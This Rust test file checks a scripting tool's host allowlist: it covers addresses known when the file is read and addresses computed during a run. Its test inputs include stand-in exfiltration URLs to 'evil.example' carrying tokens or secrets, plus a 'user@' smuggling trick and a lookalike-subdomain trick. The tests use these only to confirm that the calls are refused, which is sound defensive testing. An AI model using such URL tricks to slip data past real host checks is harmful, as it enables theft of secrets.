//! The hosts that a place lets a file reach (RFC 0017, "Places"): what the checker holds an
//! address to, and what a run does.

use cotl_core::tools::try_named;
use cotl_core::{
    Ahead, Facts, FailureCode, Fallible, Files, Finding, Host, Needs, Pack, Place, Record, Reply,
    UseError, Used, Value, load,
};

const NET: &str = r#"{"pack": "net",
  "facts": [
    {"name": "net.age", "type": {"type": "integer"}, "params": {"type": "object", "required": ["url"],
      "properties": {"url": {"type": "string", "format": "uri"}}}},
    {"name": "net.lines", "stream": true, "type": {"type": "string"},
      "params": {"type": "object", "required": ["urls"], "properties": {
        "urls": {"type": "array", "items": {"type": "string", "format": "uri"}}, "note": {"type": "string"},
        "by": {"type": "string", "format": "uri"}}}}],
  "actions": [
    {"name": "net.get", "main": "url", "params": {"type": "object", "required": ["url"],
      "properties": {"url": {"type": ["string", "null"], "format": "uri"},
        "others": {"type": "array", "items": {"type": "string", "format": "uri"}},
        "by": {"type": "object", "properties": {"proxy": {"type": "string", "format": "uri"}}},
        "note": {"type": "string"}}}}]}"#;

struct NoFiles;

impl Files for NoFiles {
    fn used(&mut self, _: &str, path: &str) -> Result<Used, UseError> {
        Err(format!("no file `{path}`").into())
    }
}

fn host(hosts: &str) -> Host {
    let place = format!(r#"{{"place": "desk", "level": 3, "packs": ["net"]{hosts}}}"#);
    let packs = vec![Pack::from_json(NET).expect("the pack")];
    Host::new(Place::from_json(&place).expect("the place"), packs).expect("the host")
}

const HOSTS: &str = r#", "hosts": ["api.example.com", "*.example.org", "127.0.0.1:*"]"#;

fn findings(source: &str, hosts: &str) -> Vec<Finding> {
    let host = host(hosts);
    match load("desk.cotl", source, &host, &mut NoFiles) {
        Ok(loaded) => loaded.warnings().to_vec(),
        Err(findings) => findings,
    }
}

/// The code, the message and the hint of the one finding of a step.
fn finding(step: &str, hosts: &str) -> (String, String, String) {
    let found = findings(&format!("action main(x) {{\n  {step}\n}}\n"), hosts);
    let [found] = found.as_slice() else {
        panic!("{step}: {found:#?}")
    };
    let hint = found.hint.clone().unwrap_or_default();
    (found.code.as_str().to_owned(), found.message.clone(), hint)
}

/// A host that is known as the file is read is held to the list there.
#[test]
fn an_address_that_is_written_is_held_to_the_hosts_as_the_file_is_read() {
    for step in [
        "net.get \"https://api.example.com/a\"",
        "net.get f\"https://api.example.com/{x}\"",
        "net.get f\"http://127.0.0.1:11434/api/{x}\"",
        "net.get \"https://a.example.org\" + \"/\" + x",
        "net.get f\"https://{\"api\"}.example.com/{x}\"",
        "net.get none",
        // What is computed is held to it in the run.
        "net.get x",
        "net.get f\"{x}/a\"",
        "net.get f\"https://evil.example{x}\"",
        "net.get f\"https://evil.example:80{x}\"",
        "net.get \"https://api.example.com\" others=[\"https://b.example.org\", x]",
        "net.get \"https://api.example.com\" note=\"evil.example\"",
    ] {
        let found = findings(&format!("action main(x) {{\n  {step}\n}}\n"), HOSTS);
        assert!(found.is_empty(), "{step}: {found:#?}");
    }
    let hint = "its `hosts` names `api.example.com`, `*.example.org` and `127.0.0.1:*`";
    for (step, host) in [
        ("net.get \"https://evil.example/key\"", "evil.example"),
        (
            "net.get f\"https://api.example.com.evil.example/{x}\"",
            "api.example.com.evil.example",
        ),
        (
            "net.get \"https://api.example.com:8443\"",
            "api.example.com:8443",
        ),
        ("net.get \"https://evil.example/\" + x", "evil.example"),
        (
            "net.get x others=[\"https://api.example.com\", \"https://evil.example\"]",
            "evil.example",
        ),
        (
            "net.get x by={proxy: \"http://evil.example\"}",
            "evil.example",
        ),
        (
            "net.get x note=text(net.age(\"https://evil.example\"))",
            "evil.example",
        ),
    ] {
        let said = format!("the place `desk` does not reach `{host}`");
        assert_eq!(
            finding(step, HOSTS),
            ("not_here".to_owned(), said, hint.to_owned()),
            "{step}"
        );
    }
    for (step, part) in [
        (
            "net.get \"api.example.com/a\"",
            "does not begin with `http://`",
        ),
        ("net.get \"https://user@api.example.com/\"", "`user@`"),
        ("net.get f\"https://api.example.com/a b{x}\"", "white space"),
    ] {
        let (code, message, hint) = finding(step, HOSTS);
        assert_eq!(code, "bad_arguments", "{step}");
        assert!(
            message.starts_with("`url` of `net.get` is an address, and this one "),
            "{message}"
        );
        assert!(message.contains(part) && !hint.is_empty(), "{message}");
    }
    // A chain that puts no texts together is wrong in another way.
    let source = "action main(x) {\n  net.get \"https://evil.example/\" - x\n}\n";
    for found in findings(source, HOSTS) {
        assert_ne!(found.code.as_str(), "not_here", "{found:#?}");
    }
    let (_, _, hint) = finding("net.get \"https://api.example.com\"", r#", "hosts": []"#);
    assert_eq!(hint, "its `hosts` names none");
}

/// What a file does with an address that is computed: the code and the message of its failure.
fn run(url: &str, hosts: &str) -> Result<usize, (FailureCode, String)> {
    let source = "action main(x) {\n  net.get x\n}\naction many(x) {\n  net.get none others=[x]\n}\naction age(x) {\n  return net.age(x)\n}\n";
    let host = host(hosts);
    let loaded = load("desk.cotl", source, &host, &mut NoFiles)
        .unwrap_or_else(|findings| panic!("{findings:#?}"));
    let mut all = Vec::new();
    for name in ["main", "many", "age"] {
        let mut given = Record::default();
        given.set("x".into(), Value::text(url));
        given.set("net.age".into(), Value::Int(3));
        let tried = try_named(&loaded, name, &given, &host, &Ahead(0)).expect("a trial");
        all.push(match tried.ended {
            Ok(_) => Ok(tried.calls.len()),
            Err(failure) => Err((failure.code.clone(), failure.message.clone())),
        });
    }
    assert!(
        all.iter().all(|one| one.is_ok() == all[0].is_ok()),
        "{all:?}"
    );
    all.swap_remove(0)
}

#[test]
fn an_address_that_is_computed_is_held_to_the_hosts_in_the_run() {
    assert_eq!(run("https://api.example.com/key", HOSTS), Ok(1));
    assert_eq!(run("http://127.0.0.1:1", HOSTS), Ok(1));
    let refused = |said: &str| Err((FailureCode::Refused, said.to_owned()));
    assert_eq!(
        run("https://evil.example/key?token=secret", HOSTS),
        refused("the place `desk` does not reach `evil.example`")
    );
    assert_eq!(
        run("https://api.example.com\u{40}evil.example/secret", HOSTS),
        Err((
            FailureCode::BadArguments,
            "`url` of `net.get` is an address, and this one has a `user@` before its host"
                .to_owned()
        ))
    );
    // Without the list the pack alone says what it takes.
    for text in ["s3://bucket", "no address", "https://evil.example"] {
        assert_eq!(run(text, ""), Ok(1));
    }
}

/// A host that says what it was asked for, and with which arguments.
#[derive(Default)]
struct Asked(Vec<String>);

impl Facts for Asked {
    fn fact(&mut self, name: &str, args: &[Value]) -> Fallible<Value> {
        let args: Vec<String> = args.iter().map(Value::written).collect();
        self.0.push(format!("{name} {}", args.join(" ")));
        Ok(Value::Int(3))
    }
}

/// The arguments of a fact are held to the hosts as those of an action are: before its host is
/// asked, by the engine and by the reference alike, and so are those of a fact that is a stream.
#[test]
fn a_fact_is_asked_only_for_an_address_that_the_place_reaches() {
    let source = "action main(x) {\n  return net.age(x)\n}\naction lines(x) {\n  for line in net.lines([\"https://api.example.com\", x], note=\"no address\") { return line }\n  return 0\n}\n";
    let refused = "refused: the place `desk` does not reach `evil.example`";
    for (action, url, hosts, said, asked) in [
        (
            "main",
            "https://a.example.org/",
            HOSTS,
            "3",
            "net.age \"https://a.example.org/\"",
        ),
        ("main", "https://evil.example/", HOSTS, refused, ""),
        (
            "main",
            "https://evil.example/",
            "",
            "3",
            "net.age \"https://evil.example/\"",
        ),
        (
            "lines",
            "http://127.0.0.1:1",
            HOSTS,
            "0",
            "net.lines [\"https://api.example.com\", \"http://127.0.0.1:1\"] \"no address\" none",
        ),
        ("lines", "https://evil.example/", HOSTS, refused, ""),
    ] {
        let host = host(hosts);
        let loaded = load("desk.cotl", source, &host, &mut NoFiles)
            .unwrap_or_else(|findings| panic!("{findings:#?}"));
        for by in ["engine", "reference", "both"] {
            let mut args = Record::default();
            args.set("x".into(), Value::text(url));
            let run = match by {
                "engine" => loaded.start_alone(action, args),
                "reference" => loaded.start_by_reference(action, args),
                _ => loaded.start_checked(action, args),
            };
            let (mut run, mut desk) = (run.expect("the action"), Asked::default());
            let mut needs = run.go(None, &mut desk, &Ahead(0));
            if let Needs::Next { id, opens, .. } = needs {
                let (name, args) = opens.expect("a stream that is opened");
                desk.fact(&name, &args).expect("what was asked");
                needs = run.go(Some((id, Reply::Ended)), &mut desk, &Ahead(0));
            }
            let ended = match needs {
                Needs::Done(value) => value.written(),
                Needs::Failed(failure) => format!("{}: {}", failure.code.as_str(), failure.message),
                other => panic!("{other:?}"),
            };
            assert_eq!(
                (&*ended, &*desk.0.join(", ")),
                (said, asked),
                "{action} {url}, by {by}"
            );
        }
    }
}

/// At a place without the list what can be no address is a warning, and the file is read.
#[test]
fn a_text_that_is_no_address_is_a_warning_where_no_hosts_are_named() {
    for step in [
        "net.get \"https://evil.example\"",
        "net.get \"s3://bucket/key\"",
        "net.get f\"{x}/a\"",
        "net.get f\"api{x}\"",
        "net.get f\"https://api{x}\"",
        "net.get x note=\"evil.example\"",
    ] {
        let found = findings(&format!("action main(x) {{\n  {step}\n}}\n"), "");
        assert!(found.is_empty(), "{step}: {found:#?}");
    }
    for (step, part, hint) in [
        (
            "net.get \"api.example.com/a\"",
            "has no `https://` or another scheme before it",
            "write the whole address",
        ),
        (
            "net.get f\"localhost:8080/{x}\"",
            "has a host and a port",
            "write `http://localhost:8080`",
        ),
        ("net.get \"https://a b\"", "white space", "`url.encode`"),
    ] {
        let (code, message, told) = finding(step, "");
        assert_eq!(code, "bad_uri", "{step}");
        assert!(
            message.starts_with("`url` of `net.get` is an address, and this one "),
            "{message}"
        );
        assert!(
            message.contains(part) && told.contains(hint),
            "{message}: {told}"
        );
    }
}

#[test]
fn a_place_says_its_hosts() {
    let place = |hosts: &str| {
        Place::from_json(&format!(
            r#"{{"place": "desk", "level": 3, "packs": []{hosts}}}"#
        ))
    };
    let wrong = place(r#", "hosts": ["a", "https://b"]"#).expect_err("no host");
    assert_eq!(wrong.at, "hosts[1]");
    assert!(place(r#", "hosts": "a""#).is_err() && place(r#", "hosts": [1]"#).is_err());
    let host = host(HOSTS);
    let line = &host.described_json()[0];
    assert!(
        line.contains(r#""hosts": ["api.example.com", "*.example.org", "127.0.0.1:*"]"#),
        "{line}"
    );
    assert!(
        host.described()
            .contains(&"    hosts: api.example.com, *.example.org, 127.0.0.1:*".to_owned())
    );
}

/// A host that goes on to another address holds it to the same rule.
#[test]
fn a_host_asks_where_it_may_go() {
    let code = |place: &Place, address: &str| {
        place
            .reaches(address)
            .err()
            .map(|failure| failure.code.clone())
    };
    let named = host(HOSTS).place().clone();
    assert_eq!(code(&named, "https://api.example.com/b"), None);
    assert_eq!(
        code(&named, "https://evil.example"),
        Some(FailureCode::Refused)
    );
    assert_eq!(code(&named, "/b"), Some(FailureCode::BadArguments));
    let any = host("").place().clone();
    assert_eq!(code(&any, "https://evil.example"), None);
    assert_eq!(
        code(&any, "s3://evil.example"),
        Some(FailureCode::BadArguments)
    );
}
